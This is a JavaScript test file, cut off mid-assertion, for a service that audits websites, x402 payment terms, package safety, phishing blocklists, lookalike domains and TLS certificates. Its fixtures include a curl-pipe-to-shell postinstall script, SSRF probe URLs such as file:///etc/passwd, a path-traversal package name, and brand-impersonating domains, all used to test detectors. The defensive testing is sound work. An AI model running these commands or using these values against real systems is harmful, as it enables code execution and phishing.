// Local test proof — no spending. Checks:
// 1) audit logic on fixture HTML + SSRF guard rejects private/local URLs
// 2) server boots in testnet mode, /health free, POST /audit unpaid -> HTTP 402
//    with PAYMENT-REQUIRED terms naming Gabbar payTo, $0.01, Base Sepolia
// 3) same 402 check in mainnet config (PayAI facilitator, Base eip155:8453) —
//    challenge only, no payment sent.
import { spawn } from "node:child_process";
import http from "node:http";
import { CheckResult, X402Result, AuditResult, AgentReadyResult, TrustResult, PrepayResult,
  PackageResult, GenerateResult, EnrichCompanyResult, LeiLookupResult, ErrorBody, Receipt,
  UrlInput, UrlMethodInput, PackageInput, CompanyInput, LeiInput, wrap } from "./schemas.mjs";
import { createGleifClient, GleifError, validateLei, normalizeName, coreName, scoreMatch, normalizeRecord } from "./gleif.mjs";
import assert from "node:assert";
import { analyzeHtml, analyzeAccessibility, analyzeLlms, analyzeMeta, analyzeRobots, analyzeHeaders, analyzeX402, combineAgentReady, scorePrepay, combineTrustVerdict, analyzeDomainAuth, checkDomainAuth, analyzeSitemap, analyzeSecurityTxt, analyzeCanonicalHreflang, analyzeStructuredData, analyzeIndexability, trustVerdictUrl, checkPhishingHosts, loadPhishingBlocklist, loadPhishingDatabaseBlocklist, parsePhishingDatabaseList, makeBlocklistGuard, analyzeLookalike, analyzeTlsCert, checkTlsCertificate, analyzeStaticContrast, contrastRatio, parseCssColor, extractTlsChain, LOOKALIKE_BRANDS, LOOKALIKE_BRAND_COUNT, parseRdapDomain, checkDomainAge, resetDomainAgeCache, resetPhishingBlocklistCache, _fetchCappedForTests, assertPublicUrl, composeLlmsTxt, normalizePackageInput, typosquatOf, scorePackageSafety, scoringEvidence, gradeFor } from "./audit.mjs";

const PAY_TO = "0x18422236484b899438833c60aE719E6C0E14Dd50";
let n = 0;
const ok = (name) => console.log(`PASS ${++n}. ${name}`);

// 1) audit logic
const good = analyzeHtml(
  `<html lang="en"><head><meta charset="utf-8"><title>A Very Good Website Title Here</title>
   <meta name="description" content="${"x".repeat(80)}"><meta name="viewport" content="width=device-width"><meta property="og:title" content="T"><link rel="canonical" href="https://example.com/"><script type="application/ld+json">{\"@context\":\"https://schema.org\",\"@type\":\"WebSite\",\"name\":\"Example\",\"url\":\"https://example.com/\"}</script></head>
   <body><h1>Hi</h1><h2>Section</h2><a href="/a">Alpha page</a><a href="/b">Beta page</a><a href="/c">Gamma page</a><img src="a.png" alt=""><form><label>Email <input type="email"></label></form><button>Send</button></body></html>`,
  "https://example.com/", 200, 300, { "content-encoding": "gzip" });
assert.equal(good.score, 100, JSON.stringify(good.checks));
ok(`audit fixture good site scores 100 (${good.passed})`);

const bad = analyzeHtml(`<html><head><title>x</title></head><body><img src="a.png"></body></html>`,
  "http://example.com/", 200, 5000, {});
assert.ok(bad.score < 50 && bad.fixes.includes("viewport_mobile") && bad.fixes.includes("img_alt"));
ok(`audit fixture bad site scores ${bad.score}, fixes=${bad.fixes.join(",")}`);

for (const u of ["http://127.0.0.1/admin", "http://localhost:4021/", "file:///etc/passwd", "http://192.168.1.1/", "https://user:pass@example.com/", "http://[::ffff:127.0.0.1]/", "http://100.64.0.1/"]) {
  await assert.rejects(() => assertPublicUrl(u), undefined, u);
}
ok("SSRF guard rejects loopback/private/local/file URLs");

const meta = analyzeMeta(
  `<html lang="en"><head><title>A Very Good Website Title Here</title><meta name="description" content="${"x".repeat(80)}">
   <meta name="viewport" content="width=device-width"><meta property="og:title" content="T">
   <meta property="og:image" content="https://example.com/i.png"><link rel="canonical" href="https://example.com/">
   <script type="application/ld+json">{\"@context\":\"https://schema.org\",\"@type\":\"WebSite\",\"name\":\"Example\",\"url\":\"https://example.com/\"}</script></head><body><h1>Hi</h1></body></html>`,
  "https://example.com/", 200);
assert.equal(meta.score, 100, JSON.stringify(meta.checks));
ok(`check/meta fixture scores 100 (${meta.passed})`);

const llms = analyzeLlms("# Site\n\n> Summary here\n\n## Docs\n- [A](https://example.com/a)\n- [B](https://example.com/b)\n- [C](https://example.com/c)\n", 200, "https://example.com/llms.txt");
assert.equal(llms.score, 100, JSON.stringify(llms.checks));
assert.equal(analyzeLlms("not found", 404, "https://example.com/llms.txt").present, false);
ok("check/llms fixture scores 100, 404 -> present=false");

const robots = analyzeRobots("User-agent: GPTBot\nDisallow: /\n\nUser-agent: *\nAllow: /\nSitemap: https://example.com/sitemap.xml\n", 200, "https://example.com/robots.txt");
assert.equal(robots.aiCrawlers.GPTBot, "blocked");
assert.equal(robots.aiCrawlers.ClaudeBot, "allowed");
ok(`check/robots: GPTBot blocked, ClaudeBot allowed, score ${robots.score}`);
const hdrs = analyzeHeaders({"strict-transport-security":"max-age=31536000","content-security-policy":"default-src 'self'","x-content-type-options":"nosniff","x-frame-options":"SAMEORIGIN","referrer-policy":"strict-origin","permissions-policy":"camera=()","cache-control":"public, max-age=3600"}, "https://example.com/", 200);
assert.equal(hdrs.grade, "A"); assert.equal(analyzeHeaders({}, "http://example.com/", 200).grade, "F");
ok(`check/headers fixture grade A good / F bare, paste-ready fixes`);

const x402terms = { x402Version: 2, resource: { url: "https://example.com/paid", description: "demo" },
  accepts: [{ scheme: "exact", network: "eip155:8453", amount: "2000", maxAmountRequired: "2000",
    asset: "0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913", payTo: PAY_TO, maxTimeoutSeconds: 300 }],
  extensions: { bazaar: { info: {} } } };
const x402hdr = Buffer.from(JSON.stringify(x402terms)).toString("base64");
const xp = analyzeX402(402, { "payment-required": x402hdr }, JSON.stringify(x402terms), "https://example.com/paid", "POST");
assert.equal(xp.is402, true); assert.equal(xp.terms.priceUsd, 0.002); assert.equal(xp.terms.payTo, PAY_TO);
assert.ok(xp.score >= 90, JSON.stringify(xp.checks));
assert.equal(analyzeX402(200, {}, "hi", "https://example.com/").verdict.startsWith("not-x402"), true);
const xbad = analyzeX402(402, { "payment-required": Buffer.from(JSON.stringify({ accepts: [{ scheme: "exact", network: "eip155:8453", amount: "999999", asset: "0x0000000000000000000000000000000000000001", payTo: "0x0000000000000000000000000000000000000000" }] })).toString("base64") }, "{}", "http://example.com/paid");
assert.ok(xbad.warnings.includes("known_usdc_asset") && xbad.warnings.includes("payto_valid") && xbad.warnings.includes("https"));
const pp = scorePrepay(xp, { txCount: 500, usdc: 12.5, eth: 0.01, isContract: false });
assert.ok(pp.verdict.startsWith("PAY") && pp.score >= 75, `prepay PAY ${pp.score}`);
const pp2 = scorePrepay({ is402: false, score: 0 }, null);
assert.ok(pp2.verdict.startsWith("AVOID"));
ok(`prepay scorer: active payTo -> PAY ${pp.score}, non-402 -> AVOID`);
ok(`check/x402 fixture: good terms score ${xp.score} priceUsd 0.002, 200->not-x402, bad asset/payTo/http warned`);
// v18: every accepts[] option evaluated, cheapest pay-safe candidate selected
{
  const hdrOf = (t) => ({ "payment-required": Buffer.from(JSON.stringify(t)).toString("base64") });
  const baseOpt = { scheme: "exact", network: "eip155:8453", amount: "2000",
    asset: "0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913", payTo: PAY_TO, maxTimeoutSeconds: 300 };
  const polyOpt = { scheme: "exact", network: "eip155:137", amount: "10000",
    asset: "0x3c499c542cEF5E3811e1192ce70d8cC03d5c3359",
    payTo: "0x1111111111111111111111111111111111111111", maxTimeoutSeconds: 300 };
  const unknownOpt = { scheme: "exact", network: "solana:mainnet", amount: "2000",
    asset: "EPjFWdd5AufqSSqeM2qN1xzybapC8G4wEGGkZwyTDt1v",
    payTo: "11111111111111111111111111111111", maxTimeoutSeconds: 300 };
  // unknown first, Base second, pricier Polygon third (different payTo):
  // previously accepts[0]-only grading called this caution/unknown.
  const multi = { x402Version: 2, accepts: [unknownOpt, baseOpt, polyOpt], extensions: { bazaar: { info: {} } } };
  const xm = analyzeX402(402, hdrOf(multi), JSON.stringify(multi), "https://example.com/paid", "POST");
  assert.equal(xm.terms.selectedOptionIndex, 1, "Base option selected behind unknown first option");
  assert.equal(xm.terms.network, "eip155:8453"); assert.equal(xm.terms.priceUsd, 0.002);
  assert.equal(xm.terms.payTo, PAY_TO); assert.equal(xm.terms.acceptsCount, 3);
  assert.equal(xm.terms.options.length, 3);
  assert.equal(xm.terms.options[0].priceUsd, null, "unknown-network option unpriced, not assumed USDC");
  assert.equal(xm.terms.options[0].knownUsdcAsset, false);
  assert.equal(xm.terms.options[1].paySafeCandidate, true);
  assert.ok(xm.score >= 90, `multi-option score ${xm.score} ${JSON.stringify(xm.checks)}`);
  assert.ok(xm.terms.optionWarnings.some((w) => w.includes("different payTo")), JSON.stringify(xm.terms.optionWarnings));
  assert.ok(xm.terms.optionWarnings.some((w) => w.includes("unknown network/asset")));
  assert.ok(xm.notChecked.some((w) => w.includes("non-EVM")), "honest notChecked for unknown chains");
  const pm = scorePrepay(xm, { txCount: 500, usdc: 12.5, eth: 0.01, isContract: false });
  assert.ok(pm.reasons.some((r) => r.includes("selected accepts[] option #1 of 3")), JSON.stringify(pm.reasons));
  // cheapest candidate wins even when it is not first (same payTo)
  const cheap = { x402Version: 2, accepts: [{ ...baseOpt, amount: "10000" },
    { ...polyOpt, amount: "2000", payTo: PAY_TO }], extensions: { bazaar: { info: {} } } };
  const xc = analyzeX402(402, hdrOf(cheap), JSON.stringify(cheap), "https://example.com/paid", "POST");
  assert.equal(xc.terms.selectedOptionIndex, 1); assert.equal(xc.terms.network, "eip155:137");
  assert.equal(xc.terms.priceUsd, 0.002, "cheapest known-USDC option priced, not first");
  // header/body mismatch hiding in option 2 previously passed
  const bodyBad = { x402Version: 2, accepts: [baseOpt, { ...polyOpt, amount: "999999" }] };
  const headOk = { x402Version: 2, accepts: [baseOpt, polyOpt], extensions: { bazaar: { info: {} } } };
  const xh = analyzeX402(402, hdrOf(headOk), JSON.stringify(bodyBad), "https://example.com/paid", "POST");
  assert.ok(xh.warnings.includes("header_body_agree"), "option-2 header/body mismatch warned");
  // no candidate: first option reported, price unknown, never claimed safe
  const none = { x402Version: 2, accepts: [unknownOpt, { ...unknownOpt, amount: "5000" }] };
  const xn = analyzeX402(402, hdrOf(none), JSON.stringify(none), "https://example.com/paid", "POST");
  assert.equal(xn.terms.selectedOptionIndex, 0); assert.equal(xn.terms.priceUsd, null);
  assert.ok(xn.warnings.includes("known_network") && xn.warnings.includes("known_usdc_asset"));
  assert.ok(xn.terms.optionWarnings.some((w) => w.includes("no pay-safe candidate")));
  // single-option regression
  assert.equal(xp.terms.selectedOptionIndex, 0); assert.equal(xp.terms.options.length, 1);
  assert.deepEqual(xp.terms.optionWarnings, []);
  ok(`v18 x402 multi-option: unknown-first -> Base #1 selected $0.002 score ${xm.score}, cheapest-candidate, option-2 header/body mismatch, no-candidate unknown, single-option unchanged`);
}

const bundle = combineAgentReady({ url: "https://example.com/", meta, llms, robots,
  headers: hdrs });
assert.equal(bundle.check, "agent-ready");
assert.equal(bundle.score, Math.round((meta.score + llms.score + robots.score + hdrs.score) / 4));
assert.ok(bundle.parts.meta && bundle.parts.llms && bundle.parts.robots && bundle.parts.headers);
assert.ok(bundle.fixes.every((f) => /^(meta|llms|robots|headers): /.test(f)), JSON.stringify(bundle.fixes));
ok(`check/agent-ready bundle combiner: score ${bundle.score} grade ${bundle.grade}, 4 parts, prefixed fixes`);
const trust = combineTrustVerdict(bundle);
assert.equal(trust.check, "trust-verdict"); assert.ok(["PAY_OK","VERIFY_FIRST","DO_NOT_PAY_YET"].includes(trust.payVerdict));
assert.ok(trust.reasons.length >= 5 && trust.note.includes("not a guarantee") && trust.phishing.status === "unknown" && trust.score <= 74, "no safety arg = UNKNOWN capped, never SAFE");
ok(`check/trust-verdict combiner: score ${trust.score} ${trust.verdict} ${trust.payVerdict}`);

const gen = composeLlmsTxt({ title: "Example Docs", summary: "Example summary", origin: "https://example.com",
  pages: [{ url: "/docs", label: "Docs" }, { url: "/about", label: "About" }, { url: "https://other.com/x", label: "Offsite" }] });
assert.ok(gen.startsWith("# Example Docs") && gen.includes("[Docs](https://example.com/docs)") && !gen.includes("other.com"));
assert.equal(analyzeLlms(gen, 200, "https://example.com/llms.txt").score, 100);
ok("generate/llms composer: spec-shaped, same-origin only, self-score 100");

// package-safety fixtures (lane B): pure scorer/normalizer, no network
assert.deepEqual(normalizePackageInput({ ecosystem: "npm", name: "express@4.19.2" }), { ecosystem: "npm", name: "express", version: "4.19.2" });
assert.deepEqual(normalizePackageInput({ ecosystem: "pypi", name: "Requests==2.32.0" }), { ecosystem: "pypi", name: "requests", version: "2.32.0" });
assert.equal(normalizePackageInput({ ecosystem: "npm", name: "@types/node" }).name, "@types/node");
assert.throws(() => normalizePackageInput({ ecosystem: "gem", name: "rails" }), /ecosystem/);
assert.throws(() => normalizePackageInput({ ecosystem: "npm", name: "../etc/passwd" }), /invalid/);
assert.equal(typosquatOf("npm", "express"), null);
assert.equal(typosquatOf("npm", "expres").closest, "express");
assert.equal(typosquatOf("pypi", "reqeusts")?.closest, "requests");
const pkgGood = scorePackageSafety({ exists: true, ecosystem: "npm", name: "express", version: "5.3.0", latestVersion: "5.3.0",
  vulns: [], installScripts: [], publishedAt: "2020-01-01T00:00:00Z", createdAt: "2010-01-01T00:00:00Z",
  weeklyDownloads: 1000000, maintainers: 5, license: "MIT", repository: "https://github.com/expressjs/express", typosquat: null });
assert.equal(pkgGood.verdict, "INSTALL_OK"); assert.ok(pkgGood.score >= 80, JSON.stringify(pkgGood));
const pkgBad = scorePackageSafety({ exists: true, ecosystem: "npm", name: "expres", version: "1.0.0", latestVersion: "1.0.0",
  vulns: [{ id: "GHSA-x", severity: "HIGH", fixed: ["1.0.1"] }],
  installScripts: [{ name: "postinstall", command: "curl https://1.2.3.4/x.sh | sh" }],
  publishedAt: new Date().toISOString(), createdAt: new Date().toISOString(),
  weeklyDownloads: 12, maintainers: 1, license: null, repository: null, typosquat: typosquatOf("npm", "expres") });
assert.equal(pkgBad.verdict, "DO_NOT_INSTALL");
assert.ok(pkgBad.flags.includes("typosquat") && pkgBad.flags.includes("suspicious_install_script") && pkgBad.flags.includes("known_vulnerabilities"), JSON.stringify(pkgBad));
const pkgGhost = scorePackageSafety({ exists: false, ecosystem: "pypi", name: "totally-real-lib-xyz", typosquat: null });
assert.equal(pkgGhost.score, 0); assert.equal(pkgGhost.verdict, "DO_NOT_INSTALL");
const pkgYanked = scorePackageSafety({ exists: true, ecosystem: "pypi", name: "requests", version: "2.0.0", latestVersion: "2.34.2",
  vulns: [], yanked: true, sdistOnly: true, publishedAt: "2020-01-01T00:00:00Z", createdAt: "2011-01-01T00:00:00Z",
  license: "Apache-2.0", repository: "https://github.com/psf/requests", typosquat: null });
assert.ok(pkgYanked.flags.includes("yanked") && pkgYanked.verdict !== "INSTALL_OK", JSON.stringify(pkgYanked));
ok(`package-safety scorer: good INSTALL_OK ${pkgGood.score}, typosquat+script+vuln DO_NOT_INSTALL ${pkgBad.score}, ghost 0, yanked flagged`);

// v6 quality regressions (promo lane B): truthful shapes, no false-clean
assert.equal(analyzeLlms("# T\n\n## Docs\n- [A](/a)\n- [B](/b)\n- [C](/c)\n", 200, "https://example.com/llms.txt").score, 80, "llms relative links count, missing blockquote summary loses points");
assert.equal(analyzeLlms("# Fake\n\n> x\n\n## Docs\n- [A](https://e.com/a)\n- [B](https://e.com/b)\n- [C](https://e.com/c)\n", 404, "https://example.com/llms.txt").score, 0, "llms 404 body cannot score");
assert.equal(analyzeLlms("<html><body>spa fallback</body></html>", 200, "https://example.com/llms.txt").present, false, "llms HTML fallback is not present");
const robots2 = analyzeRobots("User-agent: gptbot\nUser-agent: ClaudeBot\nDisallow: /\n\nUser-agent: *\nAllow: /\n", 200, "https://example.com/robots.txt");
assert.equal(robots2.aiCrawlers.GPTBot, "blocked", "robots consecutive UA group + case-insensitive");
assert.equal(robots2.aiCrawlers.ClaudeBot, "blocked", "robots shared group rules");
assert.equal(robots2.checks.find((c) => c.id === "ai_crawlers_allowed").pass, false, "robots any-blocked fails ai check");
assert.equal(analyzeRobots("User-agent: *\nDisallow: /\nAllow: /\nSitemap: https://example.com/sitemap.xml\n", 200, "https://example.com/robots.txt").aiCrawlers.GPTBot, "allowed", "robots Allow wins tie at root");
assert.equal(good.checks.length, 20, "audit page checks = 20");
assert.ok(Array.isArray(good.quickFixes) && good.markdown.includes("Score 100/100"), "audit quickFixes+markdown");
assert.equal(hdrs.checks.length, 12, "headers checks = 12");
assert.equal(analyzeHeaders({ "strict-transport-security": "max-age=0" }, "https://example.com/", 200).checks.find((c) => c.id === "hsts").pass, false, "HSTS max-age=0 fails");
assert.throws(() => normalizePackageInput({ ecosystem: "pypi", name: "a!" }), /invalid/, "pypi invalid name rejected");
const pkgNoOsv = scorePackageSafety({ exists: true, ecosystem: "npm", name: "express", version: "5.0.0", latestVersion: "5.0.0",
  vulns: [], osvOk: false, installScripts: [], publishedAt: "2020-01-01T00:00:00Z", createdAt: "2010-01-01T00:00:00Z",
  weeklyDownloads: 1000000, maintainers: 5, license: "MIT", repository: "https://github.com/expressjs/express", typosquat: null });
assert.equal(pkgNoOsv.verdict, "CAUTION", "OSV unavailable cannot be INSTALL_OK");
assert.ok(pkgNoOsv.flags.includes("osv_unavailable") && !pkgNoOsv.reasons.some((r) => r.includes("no known OSV")), "OSV unavailable not reported clean");
const pkgNoVer = scorePackageSafety({ exists: true, ecosystem: "npm", name: "express", version: "9.9.9", latestVersion: "5.0.0", versionNotFound: true, typosquat: null });
assert.equal(pkgNoVer.score, 0); assert.equal(pkgNoVer.verdict, "DO_NOT_INSTALL");
assert.equal(xbad.terms.priceUsd, null, "unknown asset priceUsd is null, not assumed USDC");
ok("v6 regressions: llms gated/spec, robots groups, 20/12 checks, HSTS0, pypi regex, OSV-failure cap, version-not-found, unknown-asset price");

// v7: phishing blocklist (injected fixtures, no network) + WCAG static
const fakeList = { blacklist: new Set(["evil.example", "sub.bad.example"]),
  whitelist: new Set(["bad.example"]), entries: 198096, version: 2, fetchedAt: Date.now() };
const phListed = await checkPhishingHosts(["login.evil.example", "sub.bad.example", "other.bad.example", "example.com"], { list: fakeList });
assert.equal(phListed.status, "listed");
assert.deepEqual(phListed.listed.map((x) => x.host), ["login.evil.example", "sub.bad.example"],
  "subdomain of entry listed; specific entry beats whitelist parent; whitelist parent shields sibling");
const phClean = await checkPhishingHosts(["example.com"], { list: fakeList });
assert.equal(phClean.status, "not_listed"); assert.ok(phClean.meaning.includes("NOT proof"));
resetPhishingBlocklistCache();
const phDown = await checkPhishingHosts(["example.com"], { fetchImpl: async () => { throw new Error("down"); } });
assert.equal(phDown.status, "unknown"); assert.ok(phDown.error.includes("UNKNOWN, not safe"));
ok("v7 phishing match: subdomain+specific-vs-whitelist, not_listed!=safe, fetch-fail=unknown");
// cache: one fetch serves repeat calls within TTL; failure after expiry -> stale, labelled
resetPhishingBlocklistCache();
let phFetches = 0;
const cfgBody = JSON.stringify({ version: 2, whitelist: [], blacklist: Array.from({ length: 1500 }, (_, i) => `bad${i}.example`) });
const fakeFetch = async () => { phFetches++; return { ok: true, status: 200, text: async () => cfgBody }; };
await loadPhishingBlocklist({ fetchImpl: fakeFetch });
await loadPhishingBlocklist({ fetchImpl: fakeFetch });
assert.equal(phFetches, 1, "blocklist cached within TTL");
const stale = await loadPhishingBlocklist({ fetchImpl: async () => { throw new Error("down"); }, now: Date.now() + 7 * 60 * 60 * 1000 });
assert.equal(stale.stale, true); assert.ok(stale.refreshError.includes("down"));
resetPhishingBlocklistCache();
await assert.rejects(() => loadPhishingBlocklist({ fetchImpl: async () => ({ ok: false, status: 503, text: async () => "" }) }), /503/);
resetPhishingBlocklistCache();
ok("v7 phishing cache: TTL hit=1 fetch, expired+fetch-fail=stale labelled, cold 503 rejects");
// listed host short-circuits before DNS/fetch (host would not resolve)
const blocked = await trustVerdictUrl("https://login.evil.example/", { list: fakeList });
assert.equal(blocked.safetyVerdict, "BLOCK"); assert.equal(blocked.score, 0); assert.equal(blocked.riskScore, 100);
assert.equal(blocked.payVerdict, "DO_NOT_PAY_YET"); assert.equal(blocked.parts, null);
assert.ok(blocked.reasons.some((r) => r.includes("not fetched")));
ok("v7 trust: listed host BLOCK/0, never fetched");
// combiner: listed overrides good signals; unknown caps; redirects penalised+reported
const trustListed = combineTrustVerdict(bundle, { phishing: phListed, redirectChain: [], redirectHops: 0, requestedUrl: "https://login.evil.example/" });
assert.equal(trustListed.score, 0); assert.equal(trustListed.safetyVerdict, "BLOCK");
const trustUnknown = combineTrustVerdict(bundle, { phishing: phDown, redirectChain: [], redirectHops: 0 });
assert.ok(trustUnknown.score <= 74 && trustUnknown.payVerdict !== "PAY_OK" && trustUnknown.safetyVerdict === "CAUTION");
const chain = [{ from: "http://a.example/", status: 301, to: "https://a.example/" },
  { from: "https://a.example/", status: 302, to: "https://b.example/" }];
const trustRedir = combineTrustVerdict({ ...bundle, url: "https://b.example/" },
  { phishing: phClean, redirectChain: chain, redirectHops: 2, requestedUrl: "http://a.example/", crossHostRedirect: true });
assert.equal(trustRedir.redirects.hops, 2); assert.equal(trustRedir.redirects.crossHost, true);
assert.ok(trustRedir.reasons.some((r) => r.includes("2 redirect hops")) && trustRedir.reasons.some((r) => r.includes("cross-host")));
assert.ok(trustRedir.safetyVerdict !== "SAFE" && !JSON.stringify(trustRedir).includes('"SAFE"'), "never SAFE verdict");
ok("v7 trust combiner: listed=0/BLOCK, unknown capped CAUTION, redirect hops+cross-host reported, never SAFE");

// v8: homograph/brand-lookalike (pure, no network)
assert.equal(analyzeLookalike("www.paypal.com").official, true);
assert.equal(analyzeLookalike("www.paypal.com").status, "no_lookalike_found");
assert.equal(analyzeLookalike("google.de").official, true, "brand ccTLD pattern not flagged");
for (const h of ["paypal-secure-login.xyz", "xn--pypal-4ve.com", "paypa1.com",
    "metarnask.io", "paypal.xyz", "login.paypal.com.evil.example", "goggle.com",
    "secure-paypal.example.com"])
  assert.equal(analyzeLookalike(h).status, "lookalike", h);
const homo = analyzeLookalike("xn--pypal-4ve.com");
assert.equal(homo.isPunycode, true); assert.ok(homo.confusables.length >= 1);
assert.ok(homo.findings.some((f) => f.kind === "mixed_script"));
const idn = analyzeLookalike("xn--mnchen-3ya.de");
assert.equal(idn.status, "no_lookalike_found", "legit single-script IDN not penalised");
assert.equal(analyzeLookalike("example.com").status, "no_lookalike_found");
assert.ok(analyzeLookalike("example.com").meaning.includes("NOT proof"));
ok("v8 lookalike: official/ccTLD ok, punycode homograph+leet+rn-skeleton+typosquat+subdomain impersonation flagged, legit IDN ok");
// v8: second blocklist (Phishing.Database MIT) parse + two-list semantics
const dbText = ["# comment", "", ...Array.from({ length: 1200 }, (_, i) => `bad${i}.example`),
  "only-in-second.example", "not a host!!", "UPPER.example"].join("\n");
const dbList = parsePhishingDatabaseList(dbText);
assert.ok(dbList.blacklist.has("only-in-second.example") && dbList.blacklist.has("upper.example"));
assert.throws(() => parsePhishingDatabaseList("a.example\nb.example"), /too few/);
const twoLists = { primary: fakeList, secondary: dbList };
const phSecond = await checkPhishingHosts(["only-in-second.example"], { lists: twoLists });
assert.equal(phSecond.status, "listed"); assert.equal(phSecond.sources.length, 2);
assert.equal(phSecond.listed[0].source, "Phishing.Database ACTIVE domains");
const phBothClean = await checkPhishingHosts(["example.com"], { lists: twoLists });
assert.equal(phBothClean.status, "not_listed");
assert.ok(phBothClean.entries > fakeList.entries, "entries sum both lists");
const phOneDown = await checkPhishingHosts(["example.com"],
  { lists: { primary: fakeList, secondary: { loadError: "down" } } });
assert.equal(phOneDown.status, "unknown", "one list down = UNKNOWN, never SAFE");
assert.ok(phOneDown.error.includes("UNKNOWN, not safe"));
const phWhiteShield = await checkPhishingHosts(["other.bad.example"],
  { lists: { primary: fakeList,
    secondary: { blacklist: new Set(["bad.example"]), whitelist: new Set(),
      entries: 1, version: null, fetchedAt: Date.now() } } });
assert.equal(phWhiteShield.status, "not_listed",
  "MetaMask whitelist shields less-specific second-list entry");
resetPhishingBlocklistCache();
let dbFetches = 0;
const dbFetch = async () => { dbFetches++; return { ok: true, status: 200, text: async () => dbText }; };
await loadPhishingDatabaseBlocklist({ fetchImpl: dbFetch });
await loadPhishingDatabaseBlocklist({ fetchImpl: dbFetch });
assert.equal(dbFetches, 1, "second list cached within TTL");
resetPhishingBlocklistCache();
let dbFailFetches = 0;
const dbFailFetch = async () => { dbFailFetches++; throw new Error("down"); };
await assert.rejects(() => loadPhishingDatabaseBlocklist({ fetchImpl: dbFailFetch }), /down/);
await assert.rejects(() => loadPhishingDatabaseBlocklist({ fetchImpl: dbFailFetch }), /down/);
assert.equal(dbFailFetches, 1, "failure backoff: second cold call fails fast, no refetch");
resetPhishingBlocklistCache();
ok("v8 second blocklist: MIT list parse, secondary-only hit listed, one-down=unknown, whitelist shield, cache+backoff");
// v8: blocklist guard refuses listed redirect hop before fetch; secondary-only listed host BLOCK
const guard = makeBlocklistGuard(twoLists);
await assert.rejects(() => guard("https://only-in-second.example/login"),
  (e) => e.code === "BLOCKLISTED_HOST" && e.host === "only-in-second.example");
const blockedSecond = await trustVerdictUrl("https://only-in-second.example/", { lists: twoLists });
assert.equal(blockedSecond.safetyVerdict, "BLOCK"); assert.equal(blockedSecond.parts, null);
assert.equal(blockedSecond.tls.status, "not_checked_blocklisted");
assert.equal(blockedSecond.domainAge.status, "not_checked_blocklisted");
assert.ok(blockedSecond.reasons.some((r) => r.includes("not fetched")));
ok("v8 guard: listed redirect hop refused pre-fetch, secondary-only hit BLOCK + tls/rdap not checked");
// v8: TLS cert analysis + injected probe (no network)
const tlsNow = Date.parse("2026-12-31T00:00:00.000Z");
const certFixture = (validTo, extra = {}) => ({ valid_from: "Jan  1 00:00:00 2026 GMT",
  valid_to: validTo, issuer: { O: "Fixture CA", CN: "Fixture CA" },
  subject: { CN: "example.com" }, fingerprint256: "AA:BB",
  subjectaltname: "DNS:example.com", ...extra });
const tlsValid = analyzeTlsCert({ host: "example.com", authorized: true,
  cert: certFixture("Jan  1 00:00:00 2028 GMT"), protocol: "TLSv1.3", now: tlsNow });
assert.equal(tlsValid.status, "valid"); assert.equal(tlsValid.issuer, "Fixture CA / Fixture CA");
assert.ok(tlsValid.daysRemaining > 300);
assert.equal(analyzeTlsCert({ host: "example.com", authorized: true,
  cert: certFixture("Jan 10 00:00:00 2027 GMT"), now: tlsNow }).status, "expiring_soon");
assert.equal(analyzeTlsCert({ host: "example.com", authorized: false,
  authorizationError: "certificate has expired",
  cert: certFixture("Jan  1 00:00:00 2026 GMT"), now: tlsNow }).status, "expired");
assert.equal(analyzeTlsCert({ host: "example.com", authorized: false,
  authorizationError: "self signed certificate",
  cert: certFixture("Jan  1 00:00:00 2028 GMT",
    { issuer: { CN: "example.com" } }), now: tlsNow }).status, "untrusted");
const tlsProbe = await checkTlsCertificate("https://example.com/", { now: tlsNow,
  tlsConnectImpl: async () => ({ authorized: true, authorizationError: null,
    cert: certFixture("Jan  1 00:00:00 2028 GMT"), protocol: "TLSv1.3" }) });
assert.equal(tlsProbe.status, "valid");
const tlsDown = await checkTlsCertificate("https://example.com/",
  { tlsConnectImpl: async () => { throw new Error("connect ECONNREFUSED"); } });
assert.equal(tlsDown.status, "unknown"); assert.ok(tlsDown.error.includes("UNKNOWN, not safe"));
assert.equal((await checkTlsCertificate("http://example.com/")).status, "not_applicable_http");
ok("v8 TLS: valid/expiring/expired/untrusted + issuer/expiry, probe-fail=unknown, http labelled");
// v8: RDAP domain age (parse + injected bootstrap/registry fetch, no network)
const rdapOld = parseRdapDomain({ status: ["client transfer prohibited"],
  entities: [{ roles: ["registrar"],
    vcardArray: ["vcard", [["fn", {}, "text", "Fixture Registrar"]]] }],
  events: [{ eventAction: "registration", eventDate: "1995-08-14T04:00:00Z" },
    { eventAction: "expiration", eventDate: "2027-08-13T04:00:00Z" }] },
  "example.com", tlsNow);
assert.equal(rdapOld.status, "known"); assert.ok(rdapOld.ageDays > 11000);
assert.equal(rdapOld.registrar, "Fixture Registrar");
assert.equal(parseRdapDomain({ events: [] }, "example.com", tlsNow).status, "unknown");
resetDomainAgeCache();
const rdapFetch = async (url) => ({ ok: true, status: 200, text: async () =>
  String(url).includes("data.iana.org")
    ? JSON.stringify({ services: [[["com"], ["https://rdap.fixture.example/com/v1/"]]] })
    : JSON.stringify({ events: [{ eventAction: "registration",
        eventDate: "2026-12-20T00:00:00Z" }] }) });
const ageYoung = await checkDomainAge("www.new-site.example.com",
  { rdapFetchImpl: rdapFetch, now: tlsNow });
assert.equal(ageYoung.status, "known"); assert.equal(ageYoung.domain, "example.com");
assert.equal(ageYoung.isSubdomain, true); assert.equal(ageYoung.ageDays, 11);
resetDomainAgeCache();
const ageDown = await checkDomainAge("example.com", { now: tlsNow,
  rdapFetchImpl: async () => { throw new Error("down"); } });
assert.equal(ageDown.status, "unknown"); assert.ok(ageDown.error.includes("UNKNOWN, not safe"));
resetDomainAgeCache();
ok("v8 RDAP: bootstrap->registry parse, registrar/age, young domain, failure=unknown");
// v8: combiner caps from lookalike/TLS/domain-age; all-good can still PAY_OK
const safetyGood = { phishing: phBothClean, lookalike: analyzeLookalike("example.com"),
  tls: tlsValid, domainAge: { ...rdapOld, host: "example.com", domain: "example.com" },
  redirectChain: [], redirectHops: 0, requestedUrl: "https://example.com/" };
const trustV8Good = combineTrustVerdict(bundle, safetyGood);
assert.ok(trustV8Good.lookalike && trustV8Good.tls && trustV8Good.domainAge);
assert.ok(trustV8Good.reasons.some((r) => r.includes("TLS valid")));
assert.ok(trustV8Good.reasons.some((r) => r.includes("domain example.com age")));
const trustLookalike = combineTrustVerdict(bundle,
  { ...safetyGood, lookalike: analyzeLookalike("paypal-secure-login.xyz") });
assert.ok(trustLookalike.score <= 39 && trustLookalike.payVerdict === "DO_NOT_PAY_YET",
